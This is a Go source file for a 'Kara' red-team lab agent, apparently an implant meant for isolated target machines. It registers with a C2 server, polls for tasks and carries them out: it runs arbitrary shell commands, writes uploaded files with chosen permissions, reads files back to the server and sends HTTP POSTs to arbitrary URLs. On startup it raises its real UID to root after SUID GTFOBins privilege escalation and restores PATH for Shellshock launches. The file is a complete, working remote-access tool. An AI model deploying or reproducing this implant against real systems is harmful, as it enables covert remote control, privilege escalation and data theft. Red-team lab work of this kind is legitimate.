// Kara redteam-lab target agent.
//
// 该二进制只由已签 redteam plan 调度到隔离靶机运行，通过本地 C2 的 HTTP 轮询
// 注册会话、领取任务并回传结果。零第三方依赖，目标端不需要 Python。
package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"os/signal"
	"os/user"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"syscall"
	"time"
)

type task struct {
	TaskID  string         `json:"task_id"`
	Op      string         `json:"op"`
	Args    map[string]any `json:"args"`
	Timeout int            `json:"timeout"`
}

type agent struct {
	baseURL   string
	token     string
	sessionID string
	role      string
	pidfile   string
	client    *http.Client
}

type registerPayload struct {
	SessionID string `json:"session_id"`
	Role      string `json:"role"`
	Host      string `json:"host"`
	User      string `json:"user"`
	UID       int    `json:"uid"`
	PID       int    `json:"pid"`
	PPID      int    `json:"ppid"`
	Platform  string `json:"platform"`
}

type resultPayload struct {
	SessionID string `json:"session_id"`
	TaskID    string `json:"task_id"`
	OK        bool   `json:"ok"`
	RC        int    `json:"rc"`
	StdoutB64 string `json:"stdout_b64"`
	StderrB64 string `json:"stderr_b64"`
	Error     string `json:"error,omitempty"`
}

func runCommand(command string, timeout time.Duration) (stdout, stderr []byte, rc int, errStr string, timedOut bool) {
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	cmd := exec.CommandContext(ctx, "/bin/sh", "-c", command)
	var outBuf, errBuf bytes.Buffer
	cmd.Stdout = &outBuf
	cmd.Stderr = &errBuf
	err := cmd.Run()
	if ctx.Err() == context.DeadlineExceeded {
		return outBuf.Bytes(), errBuf.Bytes(), 124, "timeout", true
	}
	if err != nil {
		var exitErr *exec.ExitError
		if errors.As(err, &exitErr) {
			return outBuf.Bytes(), errBuf.Bytes(), exitErr.ExitCode(), err.Error(), false
		}
		return outBuf.Bytes(), errBuf.Bytes(), 127, err.Error(), false
	}
	return outBuf.Bytes(), errBuf.Bytes(), 0, "", false
}

func acquirePIDFile(path string) (bool, error) {
	if path == "" {
		return true, nil
	}
	if raw, err := os.ReadFile(path); err == nil {
		if oldPID, convErr := strconv.Atoi(strings.TrimSpace(string(raw))); convErr == nil && oldPID > 0 && oldPID != os.Getpid() {
			if killErr := syscall.Kill(oldPID, 0); killErr == nil || errors.Is(killErr, syscall.EPERM) {
				return false, nil
			}
		}
	}
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		return false, err
	}
	if err := os.WriteFile(path, []byte(strconv.Itoa(os.Getpid())+"\n"), 0o644); err != nil {
		return false, err
	}
	return true, nil
}

func releasePIDFile(path string) {
	if path == "" {
		return
	}
	if raw, err := os.ReadFile(path); err == nil {
		if oldPID, convErr := strconv.Atoi(strings.TrimSpace(string(raw))); convErr == nil && oldPID == os.Getpid() {
			_ = os.Remove(path)
		}
	}
}

func (a *agent) request(method, path string, payload any) ([]byte, error) {
	var body io.Reader
	if payload != nil {
		raw, err := json.Marshal(payload)
		if err != nil {
			return nil, err
		}
		body = bytes.NewReader(raw)
	}
	req, err := http.NewRequest(method, a.baseURL+path, body)
	if err != nil {
		return nil, err
	}
	req.Header.Set("X-Kara-Token", a.token)
	if payload != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := a.client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	raw, readErr := io.ReadAll(io.LimitReader(resp.Body, 4*1024*1024))
	if readErr != nil {
		return nil, readErr
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return nil, fmt.Errorf("C2 HTTP %d: %s", resp.StatusCode, strings.TrimSpace(string(raw)))
	}
	return raw, nil
}

func (a *agent) register() error {
	host, _ := os.Hostname()
	username := ""
	if u, err := user.Current(); err == nil {
		username = u.Username
	}
	payload := registerPayload{
		SessionID: a.sessionID, Role: a.role, Host: host, User: username,
		UID: os.Getuid(), PID: os.Getpid(), PPID: os.Getppid(),
		Platform: runtime.GOOS + "/" + runtime.GOARCH,
	}
	_, err := a.request("POST", "/api/register", payload)
	return err
}

func (a *agent) postResult(taskID string, ok bool, rc int, stdout, stderr []byte, errStr string) {
	payload := resultPayload{
		SessionID: a.sessionID, TaskID: taskID, OK: ok, RC: rc,
		StdoutB64: base64.StdEncoding.EncodeToString(stdout),
		StderrB64: base64.StdEncoding.EncodeToString(stderr),
		Error:     errStr,
	}
	_, _ = a.request("POST", "/api/result", payload)
}

func (a *agent) poll() (*task, error) {
	path := "/api/poll?session_id=" + url.QueryEscape(a.sessionID) + "&role=" + url.QueryEscape(a.role)
	raw, err := a.request("GET", path, nil)
	if err != nil {
		return nil, err
	}
	var resp struct {
		Task *task `json:"task"`
	}
	if err := json.Unmarshal(raw, &resp); err != nil {
		return nil, err
	}
	return resp.Task, nil
}

func (a *agent) execute(t *task) (stop bool) {
	timeout := time.Duration(t.Timeout) * time.Second
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	switch t.Op {
	case "exec":
		command, _ := t.Args["command"].(string)
		stdout, stderr, rc, errStr, _ := runCommand(command, timeout)
		a.postResult(t.TaskID, rc == 0 && errStr == "", rc, stdout, stderr, errStr)
	case "upload":
		path, _ := t.Args["path"].(string)
		encoded, _ := t.Args["data_b64"].(string)
		data, err := base64.StdEncoding.DecodeString(encoded)
		if err != nil {
			a.postResult(t.TaskID, false, 1, nil, nil, "decode base64: "+err.Error())
			break
		}
		mode := os.FileMode(0o644)
		if rawMode, ok := t.Args["mode"].(float64); ok && rawMode > 0 {
			mode = os.FileMode(int(rawMode))
		}
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err == nil {
			err = os.WriteFile(path, data, mode)
		}
		if err == nil {
			err = os.Chmod(path, mode)
		}
		if err != nil {
			a.postResult(t.TaskID, false, 1, nil, nil, err.Error())
		} else {
			a.postResult(t.TaskID, true, 0, nil, nil, "")
		}
	case "read":
		path, _ := t.Args["path"].(string)
		data, err := os.ReadFile(path)
		if err != nil {
			a.postResult(t.TaskID, false, 1, nil, nil, err.Error())
		} else {
			a.postResult(t.TaskID, true, 0, data, nil, "")
		}
	case "http-post":
		target, _ := t.Args["url"].(string)
		values := url.Values{}
		if form, ok := t.Args["form"].(map[string]any); ok {
			for k, v := range form {
				values.Set(k, fmt.Sprint(v))
			}
		}
		req, err := http.NewRequest("POST", target, strings.NewReader(values.Encode()))
		if err == nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
			req.Header.Set("User-Agent", "kara-redteam-agent/2")
			client := &http.Client{Timeout: timeout}
			resp, reqErr := client.Do(req)
			if reqErr != nil {
				a.postResult(t.TaskID, false, 1, nil, nil, reqErr.Error())
				break
			}
			body, _ := io.ReadAll(io.LimitReader(resp.Body, 4*1024*1024))
			_ = resp.Body.Close()
			ok := resp.StatusCode >= 200 && resp.StatusCode < 300
			rc := 0
			errStr := ""
			if !ok {
				rc = 1
				errStr = fmt.Sprintf("http status %d", resp.StatusCode)
			}
			a.postResult(t.TaskID, ok, rc, body, nil, errStr)
			break
		}
		a.postResult(t.TaskID, false, 1, nil, nil, err.Error())
	case "stop":
		releasePIDFile(a.pidfile)
		a.postResult(t.TaskID, true, 0, nil, nil, "")
		return true
	default:
		a.postResult(t.TaskID, false, 1, nil, nil, "unknown op: "+t.Op)
	}
	return false
}

func (a *agent) run() {
	for {
		t, err := a.poll()
		if err != nil {
			time.Sleep(500 * time.Millisecond)
			continue
		}
		if t != nil && t.TaskID != "" {
			if a.execute(t) {
				return
			}
			continue
		}
		time.Sleep(250 * time.Millisecond)
	}
}

func main() {
	// SUID GTFOBins (find/env) 只把 effective UID 提到 0；agent 需主动把
	// real/effective/saved UID 也切到 0，否则 shell 子进程会掉回原实用户。
	if os.Geteuid() == 0 && os.Getuid() != 0 {
		_ = syscall.Setgid(0)
		_ = syscall.Setuid(0)
	}
	// Shellshock/CGI launches the agent from a bash environment before PATH is initialized;
	// restore a sane PATH so child commands (id, hostname, cat, ...) resolve normally.
	if os.Getenv("PATH") == "" {
		_ = os.Setenv("PATH", "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin")
	}
	baseURL := flag.String("base-url", "", "C2 base URL")
	token := flag.String("token", "", "C2 bootstrap token")
	sessionID := flag.String("session-id", "", "C2 session id")
	role := flag.String("role", "user", "declared session role")
	pidfile := flag.String("pidfile", "", "optional pidfile")
	flag.Parse()
	if *baseURL == "" || *token == "" || *sessionID == "" {
		fmt.Fprintln(os.Stderr, "kara-agent: --base-url, --token, --session-id required")
		os.Exit(2)
	}
	if ok, err := acquirePIDFile(*pidfile); err != nil || !ok {
		os.Exit(0)
	}
	defer releasePIDFile(*pidfile)
	stopCh := make(chan os.Signal, 1)
	signal.Notify(stopCh, syscall.SIGTERM, syscall.SIGINT)
	go func() {
		<-stopCh
		releasePIDFile(*pidfile)
		os.Exit(0)
	}()
	a := &agent{
		baseURL: strings.TrimRight(*baseURL, "/"), token: *token,
		sessionID: *sessionID, role: *role, pidfile: *pidfile,
		client: &http.Client{Timeout: 5 * time.Second},
	}
	for {
		if err := a.register(); err == nil {
			break
		}
		time.Sleep(500 * time.Millisecond)
	}
	a.run()
}
